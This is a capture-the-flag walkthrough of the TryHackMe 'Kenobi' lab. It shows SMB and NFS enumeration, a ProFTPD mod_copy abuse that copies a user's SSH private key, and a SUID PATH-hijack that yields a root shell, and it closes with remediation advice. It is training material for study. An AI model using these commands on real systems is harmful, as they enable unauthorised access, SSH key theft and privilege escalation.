# 🌌 TryHackMe — Kenobi

**Difficulty:** Easy  
**OS:** Linux  
**Category:** SMB / FTP / Privilege Escalation  
**Techniques:** SMB enumeration, ProFTPD exploit, NFS mount, PATH variable manipulation

---

## 📋 Summary

Kenobi involves enumerating a Samba share, leveraging a vulnerable ProFTPD server to copy SSH keys, mounting an NFS share, and escalating privileges via a misconfigured SUID binary with PATH manipulation.

---

## 🔍 Step 1 — Reconnaissance

```bash
nmap -sV -sC -p- <TARGET_IP>
```

**Key open ports:**
```
21/tcp  - FTP  (ProFTPD 1.3.5)
22/tcp  - SSH
80/tcp  - HTTP
111/tcp - rpcbind
139/tcp - Samba
445/tcp - Samba
2049/tcp - NFS
```

---

## 🔍 Step 2 — SMB Enumeration

```bash
nmap -p 445 --script=smb-enum-shares.nse,smb-enum-users.nse <TARGET_IP>
```

**Shares found:**
```
\\<TARGET_IP>\anonymous  (READ access)
\\<TARGET_IP>\IPC$
```

Connect and download files:

```bash
smbclient //<TARGET_IP>/anonymous
smb: \> ls
smb: \> get log.txt
```

`log.txt` reveals:
- SSH key generated for user `kenobi`
- ProFTPD 1.3.5 is running
- `/var/lib/jenkins` mentioned

---

## 🔍 Step 3 — NFS Enumeration

```bash
nmap -p 111 --script=nfs-ls,nfs-statfs,nfs-showmount <TARGET_IP>
```

**Mount found:** `/var` is mountable.

---

## 💥 Step 4 — ProFTPD Exploitation

ProFTPD 1.3.5 is vulnerable to `mod_copy` — allows unauthenticated file copy via `SITE CPFR` and `SITE CPTO`.

```bash
nc <TARGET_IP> 21

SITE CPFR /home/kenobi/.ssh/id_rsa
SITE CPTO /var/tmp/id_rsa
```

SSH key is now at `/var/tmp/id_rsa`.

---

## 🗂️ Step 5 — Mount NFS and Retrieve Key

```bash
mkdir /mnt/kenobiNFS
mount <TARGET_IP>:/var /mnt/kenobiNFS
ls -la /mnt/kenobiNFS/tmp/
cp /mnt/kenobiNFS/tmp/id_rsa .
chmod 600 id_rsa
ssh -i id_rsa kenobi@<TARGET_IP>
```

✅ SSH access as `kenobi`. Get flag 1:

```bash
cat /home/kenobi/user.txt
```

---

## ⬆️ Step 6 — Privilege Escalation (SUID + PATH)

Find SUID binaries:

```bash
find / -perm /4000 2>/dev/null
```

Suspicious: `/usr/bin/menu`

Run it:
```
1. status check
2. kernel version
3. ifconfig
```

Use `strings` to inspect it:

```bash
strings /usr/bin/menu
# calls: curl, uname, ifconfig — without full path!
```

Exploit PATH manipulation:

```bash
cd /tmp
echo /bin/bash > curl
chmod 777 curl
export PATH=/tmp:$PATH
/usr/bin/menu
# Select option 1 (curl)
whoami
# root
cat /root/root.txt
```

---

## 🚩 Flags

| Flag | Location |
|------|----------|
| User flag | `/home/kenobi/user.txt` |
| Root flag | `/root/root.txt` |

---

## 🛡️ Remediation

- Update ProFTPD to patch `mod_copy` vulnerability
- Restrict NFS exports with proper access controls
- Remove SUID bit from custom binaries
- Use absolute paths in all scripts and binaries